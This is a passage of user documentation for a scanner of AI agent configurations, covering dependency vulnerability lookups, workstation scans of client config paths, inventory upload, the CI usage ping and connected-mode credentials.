incomplete), the Poetry and PDM tables of a `pyproject.toml` (`[tool.poetry.dependencies]` beyond `python`, its `dev-dependencies` and groups, `[tool.pdm.dev-dependencies]`: when the file has one, the notice `osv_not_looked_up` names it and the lookup is incomplete; a `poetry.lock` beside the file is read instead), `pdm.lock`, `bun.lock` and `bun.lockb`, `Pipfile` without its lock, `setup.py`, `setup.cfg`, `constraints*.txt`, a requirements file whose name does not start with `requirements` and that no read file names with `-r`, install commands written in instructions and scripts (SW-SKL-009 judges those), docker images (OSV has no ecosystem for container images: the notice `osv_not_looked_up`), every other ecosystem, and whether vulnerable code is reachable.

Severity. SW-DEP-002 (Known malicious package) is critical and a malicious indicator. SW-DEP-001 (Dependency with a known vulnerability) takes the severity of its record: the database's own severity when the record has one (GitHub's `MODERATE` is medium), else the highest CVSS v3.0 or v3.1 base score of the record, computed by the scanner from the vector and banded as CVSS does (9.0 critical, 7.0 high, 4.0 medium, below low), else medium, with the evidence saying the severity was not rated by the source (CVSS v4 and v2 are not computed). A record OSV.dev named but whose text could not be fetched keeps its finding at medium (the notice `osv_record_unread`). No preset changes either rule. Records that alias each other are one finding, named by the malicious-package id, else the GitHub, PyPI, OSV or CVE id in that order; the finding links its record (`https://osv.dev/vulnerability/<id>`), names the package, the version and the fixed version, and a vulnerable package in thirty lock files is thirty findings, each fixed in its own file. Every report shows the line "Known vulnerabilities: N of M packages in K files looked up ..."; it says "no known vulnerabilities" only when every package was looked up and none has a record, and says that the lookup is incomplete when one was not.

A lookup that falls short is a notice, never a pass and never a failure on its own: OSV.dev not answering, an answer without the documented shape or the budget spent is the notice `osv_lookup_incomplete` with the counts, and the report's `dependencies.complete` is false. A manifest of the repository that does not parse, or that the scanner's reader fails on, is the error `unreadable` (exit 2): fix the file or leave it out with `exclude`. A baseline accepts SW-DEP findings like any other (`baseline add --osv-db DIR`, see "The baseline file"). Connected mode does not upload SW-DEP findings yet (the notice `dependency_findings_not_uploaded`); the exit code is the report's.

Data. Spellwarden ships no advisory data: each machine downloads it from the bucket or asks OSV.dev. The records come from the GitHub Advisory Database (CC BY 4.0; each GitHub record is linked under https://github.com/advisories), the PyPI Advisory Database (CC BY 4.0), OpenSSF Malicious Packages (Apache-2.0) and OSV.dev's own conversions (CC BY 4.0), and every finding links the record it reports. A malicious-package record whose name later changed hands can stay open on every version: the finding names the record and the version, OpenSSF withdraws a record shown to be wrong on an issue at github.com/ossf/malicious-packages, and a baseline entry (30 days at most) is the reviewed way out until then. SW-DEP-001 and SW-DEP-002 are measured on the oracle design before release (see "Rules measured on a set of their own").

### Scanning a workstation

`spellwarden scan --user` scans the agent configuration in your home directory instead of a repository: the MCP servers, skills, plugins and marketplaces, hooks and instruction files of Claude Code, Claude Desktop, Cursor, VS Code, Windsurf (Devin Desktop), Codex and Gemini CLI, on Linux, macOS and Windows. It reads the files of the table below for the running system, judges them with the rules of a repository scan (the `SW-MCP` rules need `--probe`, as always) and reports per client. The text and Markdown reports start with one line per client (`Claude Code: 4 servers, 2 skills, 1 plugin, 1 marketplace, 2 hooks, 2 instruction files`, or `not found`), the JSON report adds `clients` (`client`, `found`, `roots`) and each item's `clients`, and SARIF results carry `properties.clients`. Paths are shown relative to the home directory (`~/.claude.json`), or under the variable that moved them (`$CODEX_HOME/config.toml`), never as absolute paths. A Claude Code server configured for one project is the item `~/.claude.json#<project>#<name>`, and its `scope` is the project directory: `~/work/app` inside the home, `outside-home:<8 hex>/<last segment>` outside it, so no directory above the project is printed.

```
spellwarden scan --user [--inventory] [--format FMT [--output FILE]]... [--fail-on LEVEL] [--probe]
                 [--upload --device-label TEXT] [--quiet | --verbose]
```

It never changes a client file (every file is opened read-only), never starts a local server, probes remote servers only under `--probe`, sends no usage ping, and reads no `.spellwarden/config.yml`, baseline or lock: `--user` with a `PATH`, `--locked`, `--baseline` or `--config` is a usage error (exit 2). It never starts connected mode: `SPELLWARDEN_ORG`, `SPELLWARDEN_API_KEY` and the CI token variables are taken out of the environment and ignored. `--inventory` lists what is installed without judging it: no rule, no finding and no probe (`--probe` is a usage error), formats `text`, `json` and `cyclonedx` only, exit 0, or 2 when a file could not be read.

Secrets stay on the machine. An endpoint or a marketplace source is shown as `scheme://host[:port]/path`, without user name, query or fragment, with a credential in a path segment masked (since 1.16.2 also, for an endpoint, the value of a `name=value` segment whose name, read percent-decoded, ends in `key`, `apikey`, `token`, `secret`, `password`, `passwd`, `sig` or `signature`) and, since 1.16.2, every character an IRI does not allow there percent-encoded; a stdio server by its pinned command identity (`cmd:npx pkg@1.2.0 args=<hash>`) or the reason it has none; and a finding on a configuration document by its location, without an excerpt, because those files hold environment values, headers and tokens. No environment value, header, argument or `bearer_token_env_var` target is printed, written or uploaded.

Since 1.20.0 `SW-CFG-012` and `SW-CFG-013` also judge the MCP servers of Codex's `config.toml` and Gemini CLI's `settings.json`: a Gemini `trust: true`, a Codex `default_tools_approval_mode = "approve"` or a database or cluster server with write access is a high finding, so a workstation that passed can fail. `scan --user` takes no baseline: the way out is the client's own setting, or `--fail-on critical`. `--follow-links` is a usage error with `--user`: the scan already follows a link to a directory inside the home.

A symbolic link at a path of the table, at a directory the table lists entries of, or inside a skill is followed when its target is a regular file or a directory inside the home directory (the links a dotfile manager makes). The item keeps the path it was reached by, and each real file or directory is read once, so a skills directory that two clients read is one set of items with both clients. A link to a place outside the home directory that leads to files the scan reads, and a link to a directory inside a skill, is not followed and is the error `unreadable` (since 1.16.1): what it leads to is not judged, so the scan is incomplete; the error names the way out (see [Limits](#limits)). A link out of the home that leads to nothing the scan reads, and a link whose target is missing or a loop, is the notice `symlink_skipped`. With `--verbose`, a client with no file of the table is named on stderr (the notice `client_not_found`); the JSON report lists it with `found: false`. A client is found when a file or directory that only it reads exists: a directory that several clients read (`~/.agents/skills`, and `~/.claude/skills`, which VS Code reads too) is listed for the clients found, or for every client that reads it when none of them was found.

<!-- clients:start -->
| Client | Systems | Path | Reads | Source | Checked |
|---|---|---|---|---|---|
| Claude Code | all | `~/.claude.json` (`$CLAUDE_CONFIG_DIR/.claude.json` when `CLAUDE_CONFIG_DIR` is set) | MCP servers of the user scope (`mcpServers`) and of each project (`projects.<directory>.mcpServers`) | <https://code.claude.com/docs/en/claude-directory> | 2026-11-14 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/settings.json` | hooks, permissions, `enabledPlugins`, `extraKnownMarketplaces` | <https://code.claude.com/docs/en/settings> | 2026-11-14 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/skills` | skills (`<name>/SKILL.md`) | <https://code.claude.com/docs/en/claude-directory> | 2026-11-14 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/CLAUDE.md` | instruction file (`claude-md`) | <https://code.claude.com/docs/en/claude-directory> | 2026-11-14 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/rules/**/*.md` | instruction files (`claude-rule`), subfolders included | <https://code.claude.com/docs/en/memory#user-level-rules> | 2026-11-23 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/commands/**/*.md` | commands (`claude-command`), subfolders included | <https://code.claude.com/docs/en/settings-reference> | 2026-11-23 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/agents/**/*.md` | subagents (`claude-agent`), subfolders included | <https://code.claude.com/docs/en/sub-agents> | 2026-11-23 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/output-styles/*.md` | output styles (`claude-output-style`) | <https://code.claude.com/docs/en/output-styles> | 2026-11-23 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/plugins/installed_plugins.json` | installed plugins, and in each plugin's directory its skills, commands (`claude-command`), subagents (`claude-agent`), `.mcp.json`, `hooks/hooks.json` and `.claude-plugin/plugin.json` (the layout of <https://code.claude.com/docs/en/plugins/manifest-reference>) | <https://code.claude.com/docs/en/plugins/loading> | 2026-11-23 |
| Claude Code | all | `$CLAUDE_CONFIG_DIR/plugins/known_marketplaces.json` | marketplaces and their sources | <https://code.claude.com/docs/en/plugins/loading> | 2026-11-14 |
| Claude Desktop | Linux | `$XDG_CONFIG_HOME/Claude/claude_desktop_config.json` | MCP servers (`mcpServers`) | <https://modelcontextprotocol.io/docs/develop/connect-local-servers> | 2026-11-14 |
| Claude Desktop | macOS | `~/Library/Application Support/Claude/claude_desktop_config.json` | MCP servers (`mcpServers`) | <https://modelcontextprotocol.io/docs/develop/connect-local-servers> | 2026-11-14 |
| Claude Desktop | Windows | `%APPDATA%/Claude/claude_desktop_config.json` | MCP servers (`mcpServers`) | <https://modelcontextprotocol.io/docs/develop/connect-local-servers> | 2026-11-14 |
| Cursor | all | `~/.cursor/mcp.json` | MCP servers (`mcpServers`) | <https://cursor.com/docs/context/mcp> | 2026-11-14 |
| Cursor | all | `~/.cursor/hooks.json` | hooks | <https://cursor.com/docs/agent/hooks> | 2026-11-14 |
| Cursor | all | `~/.cursor/skills` | skills (`<name>/SKILL.md`) | <https://cursor.com/docs/skills> | 2026-11-23 |
| Cursor | all | `~/.agents/skills` | skills (`<name>/SKILL.md`) | <https://cursor.com/docs/skills> | 2026-11-23 |
| Cursor | all | `~/.claude/skills` | skills (`<name>/SKILL.md`) | <https://cursor.com/docs/skills> | 2026-11-23 |
| Cursor | all | `~/.codex/skills` | skills (`<name>/SKILL.md`) | <https://cursor.com/docs/skills> | 2026-11-23 |
| Cursor | all | `~/.cursor/agents/*.md` | subagents (`cursor-agent`) | <https://cursor.com/docs/subagents> | 2026-11-23 |
| Cursor | all | `~/.claude/agents/*.md` | subagents (`claude-agent`) | <https://cursor.com/docs/subagents> | 2026-11-23 |
| Cursor | all | `~/.codex/agents/*.md` | subagents (`codex-agent`) | <https://cursor.com/docs/subagents> | 2026-11-23 |
| Cursor | all | `~/.cursor/plugins/local/*` | local plugins: each plugin's `.cursor-plugin/plugin.json` or `plugin.json`, `mcp.json`, `hooks/hooks.json`, skills, rules (`cursor-mdc`), subagents (`cursor-agent`) and commands (`cursor-command`) | <https://cursor.com/docs/plugins> | 2026-11-23 |
| VS Code | all | `$COPILOT_HOME/mcp-config.json` | MCP servers (`mcpServers`) | <https://code.visualstudio.com/docs/copilot/reference/mcp-configuration> | 2026-11-14 |
| VS Code | all | `$COPILOT_HOME/skills` | skills (`<name>/SKILL.md`) | <https://code.visualstudio.com/docs/copilot/customization/agent-skills> | 2026-11-14 |
| VS Code | all | `~/.claude/skills` | skills (`<name>/SKILL.md`) | <https://code.visualstudio.com/docs/copilot/customization/agent-skills> | 2026-11-14 |
| VS Code | all | `~/.agents/skills` | skills (`<name>/SKILL.md`) | <https://code.visualstudio.com/docs/copilot/customization/agent-skills> | 2026-11-14 |
| VS Code | all | `$COPILOT_HOME/copilot-instructions.md` | instruction file (`copilot-instructions`) | <https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-config-dir-reference> | 2026-11-23 |
| VS Code | all | `$COPILOT_HOME/instructions/**/*.instructions.md` | instruction files (`github-instructions`), subfolders included | <https://code.visualstudio.com/docs/agents/reference/custom-instructions-reference> | 2026-11-23 |
| VS Code | all | `$COPILOT_HOME/agents/**/*.md` | custom agents (`github-agent`), subfolders included | <https://code.visualstudio.com/docs/agents/reference/custom-agent-file-reference> | 2026-11-23 |
| VS Code | all | `$COPILOT_HOME/hooks/*.json` | hooks (each `bash`, `powershell` and `command`) | <https://docs.github.com/en/copilot/reference/hooks-reference> | 2026-11-23 |
| VS Code | all | `$COPILOT_HOME/settings.json` | inline hooks, `enabledPlugins`, `extraKnownMarketplaces` | <https://docs.github.com/en/copilot/reference/hooks-reference> | 2026-11-23 |
| VS Code | all | `$COPILOT_HOME/installed-plugins/*/*` | installed plugins (`_direct/<source id>` included): each plugin's manifest, `.mcp.json`, hooks, skills and custom agents (`github-agent`) | <https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-plugin-reference> | 2026-11-23 |
| VS Code | all | `~/.claude/rules/**/*.md` | instruction files (`claude-rule`), subfolders included | <https://code.visualstudio.com/docs/agents/reference/ai-settings> | 2026-11-23 |
| VS Code | all | `~/.claude/CLAUDE.md` | instruction file (`claude-md`) | <https://code.visualstudio.com/docs/agents/reference/custom-instructions-reference> | 2026-11-23 |
| VS Code | all | `~/.claude/agents/**/*.md` | custom agents (`claude-agent`), subfolders included | <https://code.visualstudio.com/docs/agents/reference/custom-agent-file-reference> | 2026-11-23 |
| VS Code | Linux | `$XDG_CONFIG_HOME/Code/User/mcp.json`<br>`$XDG_CONFIG_HOME/Code/User/profiles/*/mcp.json`<br>`$XDG_CONFIG_HOME/Code - Insiders/User/mcp.json`<br>`$XDG_CONFIG_HOME/Code - Insiders/User/profiles/*/mcp.json` | MCP servers (`servers`) | <https://code.visualstudio.com/docs/copilot/reference/mcp-configuration> (the folder from <https://code.visualstudio.com/docs/configure/settings> and <https://code.visualstudio.com/docs/configure/profiles>) | 2026-11-15 |
| VS Code | macOS | `~/Library/Application Support/Code/User/mcp.json`<br>`~/Library/Application Support/Code/User/profiles/*/mcp.json`<br>`~/Library/Application Support/Code - Insiders/User/mcp.json`<br>`~/Library/Application Support/Code - Insiders/User/profiles/*/mcp.json` | MCP servers (`servers`) | <https://code.visualstudio.com/docs/copilot/reference/mcp-configuration> (the folder from <https://code.visualstudio.com/docs/configure/settings> and <https://code.visualstudio.com/docs/configure/profiles>) | 2026-11-15 |
| VS Code | Windows | `%APPDATA%/Code/User/mcp.json`<br>`%APPDATA%/Code/User/profiles/*/mcp.json`<br>`%APPDATA%/Code - Insiders/User/mcp.json`<br>`%APPDATA%/Code - Insiders/User/profiles/*/mcp.json` | MCP servers (`servers`) | <https://code.visualstudio.com/docs/copilot/reference/mcp-configuration> (the folder from <https://code.visualstudio.com/docs/configure/settings> and <https://code.visualstudio.com/docs/configure/profiles>) | 2026-11-15 |
| Windsurf (Devin Desktop) | Linux, macOS | `$XDG_CONFIG_HOME/devin/mcp_config.json` (and below `~/.config/` when `XDG_CONFIG_HOME` points elsewhere) | MCP servers (`mcpServers`, remote ones by `serverUrl` or `url`) | <https://docs.devin.ai/desktop/devin-local/customizations> | 2026-11-23 |
| Windsurf (Devin Desktop) | Windows | `%APPDATA%/devin/mcp_config.json` | MCP servers (`mcpServers`, remote ones by `serverUrl` or `url`) | <https://docs.devin.ai/desktop/devin-local/customizations> | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.devin/global_rules.md` | instruction file (`devin-rules`) | <https://docs.devin.ai/desktop/devin-local/customizations> | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.devin/rules/*.md` | instruction files (`devin-rules`) | <https://docs.devin.ai/desktop/devin-local/customizations> | 2026-11-23 |
| Windsurf (Devin Desktop) | Linux, macOS | `$XDG_CONFIG_HOME/devin/skills` (and below `~/.config/` when `XDG_CONFIG_HOME` points elsewhere) | skills (`<name>/SKILL.md`) | <https://docs.devin.ai/cli/extensibility/skills/overview> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Windows | `%APPDATA%/devin/skills` | skills (`<name>/SKILL.md`) | <https://docs.devin.ai/cli/extensibility/skills/overview> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Linux, macOS | `$XDG_CONFIG_HOME/devin/AGENTS.md`<br>`$XDG_CONFIG_HOME/devin/AGENT.md` (and below `~/.config/` when `XDG_CONFIG_HOME` points elsewhere) | instruction files (`agents-md`) | <https://docs.devin.ai/cli/extensibility/rules> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Windows | `%APPDATA%/devin/AGENTS.md`<br>`%APPDATA%/devin/AGENT.md` | instruction files (`agents-md`) | <https://docs.devin.ai/cli/extensibility/rules> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Linux, macOS | `$XDG_CONFIG_HOME/devin/agents/*.md`<br>`$XDG_CONFIG_HOME/devin/agents/*/AGENT.md` (and below `~/.config/` when `XDG_CONFIG_HOME` points elsewhere) | subagents (`devin-agent`) | <https://docs.devin.ai/cli/subagents> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Windows | `%APPDATA%/devin/agents/*.md`<br>`%APPDATA%/devin/agents/*/AGENT.md` | subagents (`devin-agent`) | <https://docs.devin.ai/cli/subagents> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Linux, macOS | `$XDG_CONFIG_HOME/devin/config.json` (and below `~/.config/` when `XDG_CONFIG_HOME` points elsewhere) | hooks (`hooks`) | <https://docs.devin.ai/cli/extensibility/hooks/overview> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | Windows | `%APPDATA%/devin/config.json` | hooks (`hooks`) | <https://docs.devin.ai/cli/extensibility/hooks/overview> (the folder from <https://docs.devin.ai/desktop/devin-local/customizations>) | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.agents/skills` | skills (`<name>/SKILL.md`) | <https://docs.devin.ai/cli/extensibility/skills/overview> | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.codeium/windsurf/mcp_config.json`<br>`~/.codeium/windsurf-next/mcp_config.json`<br>`~/.codeium/windsurf-insiders/mcp_config.json` | MCP servers (`mcpServers`, remote ones by `serverUrl` or `url`) | <https://docs.devin.ai/cli/reference/configuration/read-config-from> | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.codeium/windsurf/skills`<br>`~/.codeium/windsurf-next/skills`<br>`~/.codeium/windsurf-insiders/skills` | skills (`<name>/SKILL.md`) | <https://docs.devin.ai/cli/extensibility/skills/overview> | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.codex/skills` | skills (`<name>/SKILL.md`) | <https://docs.devin.ai/cli/reference/configuration/read-config-from> | 2026-11-23 |
| Windsurf (Devin Desktop) | all | `~/.copilot/skills` | skills (`<name>/SKILL.md`) | <https://docs.devin.ai/cli/reference/configuration/read-config-from> | 2026-11-23 |
| Codex | all | `$CODEX_HOME/config.toml` | MCP servers (`[mcp_servers.<id>]`), hooks (`[hooks]`, `notify`), plugins (`[plugins]`), marketplaces (`[marketplaces]`) | <https://learn.chatgpt.com/docs/config-file/config-reference> | 2026-11-14 |
| Codex | all | `$CODEX_HOME/hooks.json` | hooks | <https://learn.chatgpt.com/docs/hooks> | 2026-11-14 |
| Codex | all | `~/.agents/skills` | skills (`<name>/SKILL.md`) | <https://learn.chatgpt.com/docs/build-skills> | 2026-11-14 |
| Codex | all | `$CODEX_HOME/AGENTS.md`<br>`$CODEX_HOME/AGENTS.override.md` | instruction files (`codex-agents-md`) | <https://learn.chatgpt.com/docs/agent-configuration/agents-md> | 2026-11-14 |
| Codex | all | `$CODEX_HOME/prompts/*.md` | custom prompts (`codex-prompt`) | <https://learn.chatgpt.com/docs/custom-prompts> | 2026-11-23 |
| Codex | all | `$CODEX_HOME/plugins/cache/*/*/*` | installed plugins (`<marketplace>/<plugin>/<version>`): each plugin's `plugin.json` or `.codex-plugin/plugin.json`, `mcp.json` or `.mcp.json`, `hooks/hooks.json` and skills | <https://developers.openai.com/plugins/build/plugins> | 2026-11-23 |
| Gemini CLI | all | `~/.gemini/settings.json` | MCP servers (`mcpServers`; `url` is SSE, `httpUrl` streamable HTTP), hooks | <https://geminicli.com/docs/reference/configuration> | 2026-11-14 |
| Gemini CLI | all | `~/.gemini/extensions` | extensions (plugins): each `<name>/gemini-extension.json` with its MCP servers, `hooks/hooks.json`, the context files it names, its skills (`skills/<name>/SKILL.md`) and subagents (`agents/*.md`, `gemini-agent`) | <https://geminicli.com/docs/extensions/reference/> | 2026-11-23 |
| Gemini CLI | all | `~/.gemini/GEMINI.md` | instruction file (`gemini-md`) | <https://geminicli.com/docs/cli/gemini-md/> | 2026-11-14 |
| Gemini CLI | all | `~/.gemini/skills` | skills (`<name>/SKILL.md`) | <https://geminicli.com/docs/cli/skills/> | 2026-11-14 |
| Gemini CLI | all | `~/.agents/skills` | skills (`<name>/SKILL.md`) | <https://geminicli.com/docs/cli/skills/> | 2026-11-14 |
| Gemini CLI | all | `~/.gemini/agents/*.md` | subagents (`gemini-agent`) | <https://geminicli.com/docs/core/subagents/> | 2026-11-23 |

Not read:

- Windsurf's `~/.codeium/windsurf/memories/global_rules.md`: only an archived page from before the rename to Devin Desktop names it.
- Codex's `$CODEX_HOME/skills/` as Codex's own: no OpenAI page names it any more; Cursor and Devin Desktop document loading `~/.codex/skills/`, so it is read as their directory.
- The `mcp.json` files of VS Code's remote and WSL servers (under `~/.vscode-server/` and `~/.vscode-server-insiders/`): the documentation names no path for them.
- VS Code's user instruction files, prompt files and custom agents of the user profile (the deprecated Local harness keeps them in the profile's user data): the documentation names no path. Copilot's `$COPILOT_HOME/instructions/` and `$COPILOT_HOME/agents/` are read.
- Claude Code's plugins when `CLAUDE_CODE_PLUGIN_CACHE_DIR` moves them out of `$CLAUDE_CONFIG_DIR/plugins/`, the components a plugin declares outside its standard layout, a plugin's `output-styles/`, `workflows/`, `monitors/` and `.lsp.json`, and MCP bundles (`.mcpb`, `.dxt`).
- System-wide managed files outside the home directory (`/etc/claude-code/`, `/etc/gemini-cli/`, `C:\ProgramData\`), which belong to an administrator, not to the user.
- Cursor's `~/.cursor/rules/`: one help page names it without a format, and the rules page says user rules are kept in Cursor's settings, not in files.
- Claude Desktop extensions: no Anthropic page names where they are installed.
- Windsurf's global workflows (`~/.codeium/windsurf/global_workflows/`): they run only when the user asks, and Devin Local does not support them.
- Files that need a parser or a rule the scanner does not have: Codex's `rules/*.rules`, `agents/*.toml` and profile files `<name>.config.toml`; Gemini CLI's `commands/**/*.toml` and `policies/*.toml`, in the home and in extensions, and `GEMINI_CLI_HOME`; Copilot's `lsp-config.json` and the folders `skillDirectories` names; Claude Code's `workflows/*.js`; and the settings keys that run commands besides `hooks` (`statusLine`, `apiKeyHelper` and others).
<!-- clients:end -->

The table follows each client's own documentation: a row stays only while its source names the path, or names the file while the pages in the row give its folder (VS Code's user and profile `mcp.json`, and the Devin Desktop folder of the Windsurf rows), and carries the date it was checked; when a client moves its files (Windsurf became Devin Desktop), the old place moves to "Not read" until a release reads the new one. The tests read a fixture home for each system; CI runs on Linux and Windows, so macOS is covered by its fixture home.

#### Uploading a workstation inventory

An organisation on the Enterprise plan can collect these inventories. An owner or manager creates a key with access Workstation under Settings, API keys, and developers (or a device management tool) set two variables that only `scan --user --upload` reads:

```
SPELLWARDEN_WORKSTATION_ORG=<slug> SPELLWARDEN_WORKSTATION_KEY=swk_... spellwarden scan --user --upload --device-label "Anna's laptop"
```

They are not `SPELLWARDEN_ORG` and `SPELLWARDEN_API_KEY` on purpose: either of those switches every repository scan on the machine to connected mode, which a workstation key cannot establish, while a repository scan never reads the workstation variables (it only takes the key out of its environment). Either variable missing or malformed is the error `workstation_no_credential`, before any client file is read (exit 2). The upload is off unless `--upload` is given; `SPELLWARDEN_UPLOAD` and the settings file do not apply to `--user`.

The first upload needs `--device-label` (1 to 64 characters after control and zero-width characters are removed; else the error `workstation_label_missing`, exit 2). It creates the state file `workstation.json` in the user configuration directory (`$XDG_CONFIG_HOME/spellwarden/`, `~/Library/Application Support/spellwarden/` or `%APPDATA%\spellwarden\`, mode 0600 where the system has modes), holding a random install id and the label and no credential. Later uploads reuse both unless `--device-label` is given again, and deleting the file makes the next upload a new device. Only an upload run writes it.

After the scan and before any report is written, the command sends one request, `POST https://dash.spellwarden.ai/api/v1/orgs/<slug>/workstations/inventory`, with the network rules of connected mode (HTTPS, public addresses only, no redirect, 10 seconds, one retry after a 429 or a 5xx). The body holds the label and the install id, the operating system, the scanner and rules versions, whether the scan was complete, the clients found with at most 8 of their roots and the number of them (`roots_total`, since 1.16.2; a server that does not know the field ignores it), each item (kind, name, home-relative path, project directory, transport, endpoint, command identity or its reason, plugin, marketplace, instruction format and clients), each finding (its item, rule id, severity, line and whether a baseline accepted it) and the codes and paths of at most 50 errors and 50 notices with their totals. It holds no message, excerpt, environment value, header or argument. Success is the notice `workstation_uploaded`; any other answer is the error `workstation_upload_failed` with the server's code (`plan_required`, `device_limit`, `inventory_too_large`, `api_key_revoked`, `workstation_key_required`, `rate_limited`) and its message, exit 2, because an inventory you asked to send must not vanish silently; a failure of the command itself while it uploads is the same error with the code `crash`. Over 1 MiB, 2,000 items or 1,000 findings nothing is sent (`workstation_upload_too_large`, exit 2). Every report carries the outcome (since 1.16.0): the text and JSON reports list the notice or the error, the Markdown report lists the error, a CycloneDX document counts the error in its `spellwarden:errors` property and says `false` in `spellwarden:complete` and `2` in `spellwarden:exit_code`, the JSON report's `exit_code` is 2 after a failure, a SARIF file names the errors in its run's `invocations` when the upload failed, and a GitLab Code Quality file lists findings only, so there the exit code alone says that the upload failed. The reports hold no timestamp: the notice names the device, and the server's time of the upload is in the stderr line only. The outcome is also printed on stderr, after the reports are written.

### The usage ping

In CI, and only in CI, each `spellwarden scan` sends one request at the end to `https://dash.spellwarden.ai/api/public/ping`. It lets us count how many organisations run the free scanner and how many runs checked an A2A agent card. The ping is pseudonymous, not anonymous, and carries exactly six fields:

| Field | Value |
|---|---|
| `schema` | `1` |
| `version` | the scanner version |
| `rules_version` | the rules version |
| `ci` | `github`, `gitlab` or `other` |
| `org` | a SHA-256 hash of the installation identity, or `null` |
| `a2a` | `true` when the run checked at least one agent card (one of the repository's, or a remote agent's that was fetched), else `false` |

The installation identity is the forge host plus the GitHub account's numeric id (`github:github.com:1234567`), the GitLab top-level group's path (`gitlab:gitlab.com:acme`), or the owner in the `origin` remote elsewhere. It is hashed as `sha256("spellwarden-ping-v1:" + identity)`. Anyone who knows an identity can compute its hash, which is why we call it pseudonymous. One company on GitHub and on GitLab is two identities; a self-managed GitLab or GitHub Enterprise Server is its own; renaming a GitLab top-level group starts a new one. The identity cannot be joined to an organisation of the hosted product.

The server keeps one row per hashed identity and ISO week: the number of runs, the number of those that checked an agent card (`a2a_runs`), the first and last time seen, the last scanner and rules versions and the CI kind. The row holds no IP address and no user agent, and is deleted 400 days after the end of its week. To limit abuse, the rate limiter keeps the sending address for one hour. Like every request to the service, the ping also appears in the technical logs, kept for 90 days, with the address it arrived from (usually one of the content delivery network's). No repository content is sent; the ping carries one yes-or-no fact derived from it: whether the run checked an agent card, from the repository or from an agent you listed. No card, address or count of cards is sent. Nothing is sent from a local run, by `scan --user` (in CI too) or by `lock`, `baseline`, `rules` or `version`.

Switch it off with any of: `--no-telemetry`, `SPELLWARDEN_TELEMETRY=off` (or `0`, `false`, `no`), `DO_NOT_TRACK=1`, `telemetry: false` in `.spellwarden/config.yml`, or the `telemetry: false` input of the Action or the GitLab component. A failed or slow ping never changes a report or an exit code. `spellwarden scan --staged`, which the pre-commit hook runs since 1.19.0, never sends it.

### Connected mode

Connected mode links a scan to a Spellwarden organisation. The organisation's CI policy decides which rules and which policy pack the run applies, the registry gate (Enterprise) fails a run that adds or changes a skill, MCP server, plugin or marketplace the private registry does not admit, and the results go to the Repositories page of the dashboard. It needs a Team plan (a trial counts); the gate needs the Enterprise plan. Without a credential, without `SPELLWARDEN_ORG` and without `connected.required` the command is the free scanner of every section above, unchanged apart from the rules version and the three gate rules in the rules table. A `connected:` key in `.spellwarden/config.yml` is refused by a 1.0 or 1.1 scanner, so requiring connected mode presupposes 1.2.0 everywhere the repository is scanned.

#### Turning it on

There are two credentials, and a run uses one of them. Both set is the error `connected_config`.

- **A CI connection** (recommended). An administrator adds a CI connection for your GitHub account or organisation, or your GitLab group, under Settings, CI connections. The pipeline then proves who it is with the OIDC token its code host issues, and nothing secret is stored in the repository. Set `SPELLWARDEN_ORG` to the organisation's slug (`^[a-z0-9-]{2,64}$`, the part of the dashboard address after `dash.spellwarden.ai/`). On GitHub the job needs `permissions: id-token: write`, and the command asks the Actions token endpoint itself for a token whose audience is `https://dash.spellwarden.ai/ci/<slug>`. On GitLab the job declares `id_tokens` with that audience and passes it as `SPELLWARDEN_ID_TOKEN`. The GitHub Action takes the slug as its `org` input and the GitLab component as its `org` input.
- **A CI key.** For a pipeline that cannot use a CI connection, create a key with access CI under Settings, API keys, and pass it as the secret `SPELLWARDEN_API_KEY` (`swk_` and 40 characters). The key is a secret that every workflow of the repository can read, which a CI connection avoids. Results uploaded with a key are shown as reported with a CI key: they are not the repository's attested state and do not count in the trust score. The first upload binds the repository to the key; after the old key is revoked, the next upload rebinds it. A key for read or write access, a connector token (`swc_`) or a CI token (`swt_`) is refused.

The command reads these variables once, keeps them as secrets that print as `***`, removes them from its environment, and gives every program it starts an explicit environment. A workstation uploads its inventory with a key of another kind, through other variables, and never in connected mode: see "Uploading a workstation inventory". There is no flag and no settings key for a credential, and no message, report or upload body ever holds one.

```yaml
# .spellwarden/config.yml
connected:
  pack: 3f2a0c9d4b7e4d1f8a6b5c2e9d0f1a37@1.4   # optional: a pack id (baseline or 32 hex), optionally @version, from the organisation's allowed list
  upload: true                                  # optional, default true: upload the results in CI
  required: false                               # optional, default false: a run that cannot connect exits 2 instead of falling back to free mode
```

`upload` has the flags `--upload` and `--no-upload` and the variable `SPELLWARDEN_UPLOAD`; a flag wins over the variable, which wins over the file. `pack` and `required` are the repository's statement: they have no flag and no variable, and on a pull or merge request they are read from the base revision's `.spellwarden/config.yml`, even when `--config FILE` names another file (the notice `settings_from_base` says so). `--as-of` is refused in connected mode, because the server works out when baseline entries expire. In free mode the `connected` mapping is read, validated and ignored.

#### What is sent

